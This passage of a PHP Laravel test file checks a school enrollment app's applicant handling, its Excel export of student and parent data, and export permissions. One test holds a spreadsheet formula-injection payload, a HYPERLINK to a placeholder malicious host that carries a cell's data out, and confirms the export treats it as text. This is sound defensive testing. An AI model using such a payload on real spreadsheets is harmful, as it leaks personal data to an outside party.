        $matricula = $this->yaMatriculadoEsteAnio('retirado', '7-1');
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => DB::table('grupos')->where('codigo', '7-2')->value('id')]);

        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/devolver")->assertSessionHasNoErrors();

        // La matrícula no se borra: vuelve a retirada, con la novedad.
        $m = DB::table('matriculas')->find($matricula);
        $this->assertSame('retirado', $m->estado);
        $this->assertNotNull($m->fecha_retiro);
        $this->assertDatabaseHas('novedades_matricula', ['matricula_id' => $matricula, 'tipo' => 'deshabilitada', 'estado_nuevo' => 'retirado']);
        $this->assertSame(SolicitudInscripcion::PENDIENTE, $this->solicitud->fresh()->estado);
    }

    public function test_no_se_devuelve_si_ya_tiene_matricula_el_anio_siguiente()
    {
        $grupos = $this->grupos();
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres());
        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/matricular", ['grupo_id' => $grupos['7-2']]);
        $m = DB::table('matriculas')->first();
        $actual = DB::table('anios_lectivos')->find($m->anio_lectivo_id);
        $siguiente = DB::table('anios_lectivos')->insertGetId(['anio' => $actual->anio + 1, 'estado' => 'planeado', 'created_at' => now(), 'updated_at' => now()]);
        DB::table('matriculas')->insert(['estudiante_id' => $m->estudiante_id, 'anio_lectivo_id' => $siguiente, 'grado_id' => DB::table('grados')->where('numero', 8)->value('id'),
            'sede_id' => $m->sede_id, 'condicion' => 'antiguo', 'estado' => 'activo', 'created_at' => now(), 'updated_at' => now()]);

        $this->actingAs($usuario)->post("/inscritos/{$this->solicitud->id}/devolver")
            ->assertSessionHasErrors(['devolver' => 'Ya tiene matrícula en '.($actual->anio + 1).' (lo promovieron): quita primero esa matrícula.']);
        $this->assertSame(2, DB::table('matriculas')->count());
    }

    /** El Excel de inscritos que baja $usuario, como hoja. */
    private function excel(User $usuario): Worksheet
    {
        $respuesta = $this->actingAs($usuario)->get('/inscritos/excel/descargar');
        $respuesta->assertOk();
        $this->assertStringStartsWith('attachment; filename=INSCRITOS-', $respuesta->headers->get('Content-Disposition'));
        $archivo = tempnam(sys_get_temp_dir(), 'inscritos');
        file_put_contents($archivo, $respuesta->streamedContent());
        $hoja = IOFactory::load($archivo)->getActiveSheet();
        unlink($archivo);

        return $hoja;
    }

    /** La fila $fila de la hoja, por encabezado. */
    private function filaPorEncabezado(Worksheet $hoja, int $fila = 2): array
    {
        $tabla = $hoja->toArray(null, false, false);

        return array_combine($tabla[0], array_map(fn ($v) => $v ?? '', $tabla[$fila - 1]));
    }

    public function test_el_excel_trae_todo_lo_del_formulario()
    {
        $usuario = User::factory()->create();
        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres(madre: ['correo' => 'madre@correo.com']))
            ->assertSessionHasNoErrors();

        $hoja = $this->excel($usuario);
        $fila = $this->filaPorEncabezado($hoja);

        // Las once de siempre en su lugar; lo demás, por secciones como en el formulario.
        $this->assertSame([
            'Grado', 'Nombre Estudiante', 'Documento', 'Fecha Nacimiento', 'Estado', 'Acudiente', 'Parentesco',
            'Documento Acudiente', 'Teléfono Acudiente', 'Correo Acudiente', 'Sede Preferida',
            'Fecha Inscripción',
            'Tipo Documento', 'Ciudad Expedición', 'Sexo', 'País Nacimiento', 'Ciudad Nacimiento',
            'Jornada', 'Tipo de Sangre', 'SISBÉN', 'EPS', 'Grupo Étnico', 'Discapacidad',
            'Dirección', 'Barrio', 'Teléfono Principal', 'Otro Teléfono', 'Correo Electrónico',
            'Fecha Nacimiento Acudiente', 'Ciudad Expedición Acudiente', 'Dirección Acudiente', 'Barrio Acudiente', 'Otro Teléfono Acudiente',
            'Madre', 'Documento Madre', 'Fecha Nacimiento Madre', 'Teléfono Madre', 'Correo Madre', 'Ocupación Madre', 'Dirección Madre', 'Barrio Madre',
            'Padre', 'Documento Padre', 'Fecha Nacimiento Padre', 'Teléfono Padre', 'Correo Padre', 'Ocupación Padre', 'Dirección Padre', 'Barrio Padre',
        ], array_keys($fila));

        $this->assertStringStartsWith(now()->toDateString().' ', $fila['Fecha Inscripción']);
        unset($fila['Fecha Inscripción']);
        $this->assertSame([
            'Grado' => DB::table('grados')->where('numero', 7)->value('nombre'),
            'Nombre Estudiante' => 'Gómez Rentería, Sara',
            'Documento' => '1109555001',
            'Fecha Nacimiento' => '2014-03-12',
            'Estado' => 'Pendiente',
            'Acudiente' => 'Rentería Mier, Martha',
            'Parentesco' => 'Madre',
            'Documento Acudiente' => '67000408',
            'Teléfono Acudiente' => '3187184003',
            'Correo Acudiente' => 'acudiente@correo.com',
            'Sede Preferida' => '',
            'Tipo Documento' => 'T.I.',
            'Ciudad Expedición' => 'Cali',
            'Sexo' => 'Femenino',
            'País Nacimiento' => 'Colombia',
            'Ciudad Nacimiento' => 'Cali',
            'Jornada' => 'Mañana',
            'Tipo de Sangre' => 'O+',
            'SISBÉN' => 'Nivel 1',
            'EPS' => 'Emssanar',
            'Grupo Étnico' => 'Mestizo',
            'Discapacidad' => '',
            'Dirección' => 'Calle 73 # 7M-18',
            'Barrio' => 'Alfonso López',
            'Teléfono Principal' => '3001234567',
            'Otro Teléfono' => '3950011',
            'Correo Electrónico' => 'familia@correo.com',
            'Fecha Nacimiento Acudiente' => '1986-07-02',
            'Ciudad Expedición Acudiente' => 'Cali',
            // «Vive con el estudiante»: su dirección es la de la residencia.
            'Dirección Acudiente' => 'Calle 73 # 7M-18',
            'Barrio Acudiente' => 'Alfonso López',
            'Otro Teléfono Acudiente' => '3950011',
            'Madre' => 'Rentería Mier, Martha',
            'Documento Madre' => 'C.C. 67000408',
            'Fecha Nacimiento Madre' => '1986-07-02',
            'Teléfono Madre' => '3187184003',
            'Correo Madre' => 'madre@correo.com',
            'Ocupación Madre' => 'Comerciante',
            'Dirección Madre' => 'Calle 73 # 7M-18',
            'Barrio Madre' => 'Alfonso López',
            // Sin datos conocidos del padre: se dice, y lo que quedó escrito antes no sale.
            'Padre' => 'No registra',
            'Documento Padre' => '', 'Fecha Nacimiento Padre' => '', 'Teléfono Padre' => '', 'Correo Padre' => '',
            'Ocupación Padre' => '', 'Dirección Padre' => '', 'Barrio Padre' => '',
        ], $fila);

        // Los números siguen siendo texto (sin perder ceros ni volverse 6,7E+7).
        $this->assertSame(DataType::TYPE_STRING, $hoja->getCell('C2')->getDataType());
        // El encabezado y el nombre quedan fijos, y todas las columnas se filtran.
        $this->assertSame('C2', $hoja->getFreezePane());
        $this->assertSame('A1:AW2', $hoja->getAutoFilter()->getRange());
    }

    public function test_en_el_excel_los_otros_salen_con_lo_que_escribio_la_familia_y_las_respuestas_extra_van_al_final()
    {
        DB::table('solicitudes_inscripcion')->where('id', $this->solicitud->id)->update([
            'sexo' => 'M', 'sisben' => 'B',
            'tipo_documento' => 'Otro', 'tipo_documento_otro' => 'Permiso Especial de Permanencia',
            'acudiente_parentesco_id' => DB::table('parentescos')->where('nombre', 'Otro')->value('id'), 'acudiente_parentesco_otro' => 'Padrino',
            'discapacidad' => 'Baja visión',
            // Importada del formulario de Google: las preguntas sin columna propia.
            'datos_adicionales' => json_encode([
                ['pregunta' => '¿Cursó preescolar?', 'respuesta' => 'Sí'],
                ['pregunta' => '=Tipo de vivienda', 'respuesta' => 'Arrendada'],
            ], JSON_UNESCAPED_UNICODE),
        ]);
        // Otra importada, con una pregunta que la primera no tiene (y sin la de vivienda).
        $otra = (array) DB::table('solicitudes_inscripcion')->where('id', $this->solicitud->id)->first();
        unset($otra['id']);
        DB::table('solicitudes_inscripcion')->insert([...$otra, 'primer_apellido' => 'Zapata', 'numero_documento' => '1109555002', 'sisben' => 'ninguno',
            'tipo_documento' => 'R.C.', 'tipo_documento_otro' => null,
            'datos_adicionales' => json_encode([
                ['pregunta' => 'Especialidad que prefiere en 10.º', 'respuesta' => 'Electricidad'],
                ['pregunta' => '¿Cursó preescolar?', 'respuesta' => 'No'],
            ], JSON_UNESCAPED_UNICODE)]);

        $hoja = $this->excel(User::factory()->create());
        $gomez = $this->filaPorEncabezado($hoja, 2);
        $zapata = $this->filaPorEncabezado($hoja, 3);

        $this->assertSame(['Otro: Padrino', 'Permiso Especial de Permanencia', 'Masculino', 'Grupo B', 'Baja visión'],
            [$gomez['Parentesco'], $gomez['Tipo Documento'], $gomez['Sexo'], $gomez['SISBÉN'], $gomez['Discapacidad']]);
        $this->assertSame(['R.C.', 'No tiene'], [$zapata['Tipo Documento'], $zapata['SISBÉN']]);

        // Una columna por pregunta, después de todo lo demás y en el orden en que aparecen.
        $this->assertSame(['Barrio Padre', '¿Cursó preescolar?', '=Tipo de vivienda', 'Especialidad que prefiere en 10.º'], array_slice(array_keys($gomez), -4));
        $this->assertSame(['Sí', 'Arrendada', ''], array_values(array_slice($gomez, -3)));
        $this->assertSame(['No', '', 'Electricidad'], array_values(array_slice($zapata, -3)));
        // Una pregunta que empieza con «=» tampoco es una fórmula.
        $this->assertSame(DataType::TYPE_STRING, $hoja->getCell('AY1')->getDataType());
        $this->assertSame('=Tipo de vivienda', $hoja->getCell('AY1')->getValue());
    }

    public function test_en_el_excel_la_madre_fallecida_se_dice_y_sin_padres_van_vacias()
    {
        $usuario = User::factory()->create();
        $fila = $this->filaPorEncabezado($this->excel($usuario));
        // Aún sin registrar la madre ni el padre: vacías, pero la fila sale.
        $this->assertSame('Gómez Rentería, Sara', $fila['Nombre Estudiante']);
        $this->assertSame(['', ''], [$fila['Madre'], $fila['Padre']]);

        $this->actingAs($usuario)->put("/inscritos/{$this->solicitud->id}/padres", $this->padres(
            madre: ['situacion' => 'fallecido', 'es_acudiente' => false],
            padre: ['situacion' => 'fallecido', 'es_acudiente' => false],
        ));
        $fila = $this->filaPorEncabezado($this->excel($usuario));
        $this->assertSame(['Fallecida', 'Fallecido', ''], [$fila['Madre'], $fila['Padre'], $fila['Documento Madre']]);
    }

    public function test_un_igual_en_la_direccion_no_es_una_formula_en_el_excel_de_inscritos()
    {
        $ataque = '=HYPERLINK("http://sitio-malo.test/?d="&C2,"Ver")';
        $this->solicitud->update(['direccion' => $ataque, 'barrio' => '=1+1']);

        $hoja = $this->excel(User::factory()->create());
        $tabla = $hoja->toArray(null, false, false);
        $columna = array_search('Dirección', $tabla[0], true) + 1;
        $celda = $hoja->getCell([$columna, 2]);
        $this->assertSame($ataque, $celda->getValue());
        $this->assertSame(DataType::TYPE_STRING, $celda->getDataType());
        $this->assertSame(DataType::TYPE_STRING, $hoja->getCell([$columna + 1, 2])->getDataType());
    }

    public function test_el_excel_de_inscritos_es_solo_con_su_permiso()
    {
        $this->get('/inscritos/excel/descargar')->assertRedirect('/login');

        // El docente ve los inscritos, pero no baja el Excel (lleva la EPS y los datos de los padres).
        $docente = User::factory()->create(['rol_id' => Rol::where('nombre', 'docente')->value('id')]);
        $this->actingAs($docente)->get('/inscritos')->assertOk()
            ->assertInertia(fn (Assert $page) => $page->where('auth.permisos', fn ($p) => ! collect($p)->contains('exportar-inscritos')));
        $this->actingAs($docente)->get('/inscritos/excel/descargar')->assertForbidden();

        // Coordinación y secretaría sí.
        foreach (['coordinacion', 'secretaria'] as $rol) {
            $this->actingAs(User::factory()->create(['rol_id' => Rol::where('nombre', $rol)->value('id')]))
                ->get('/inscritos/excel/descargar')->assertOk();
        }
    }
}
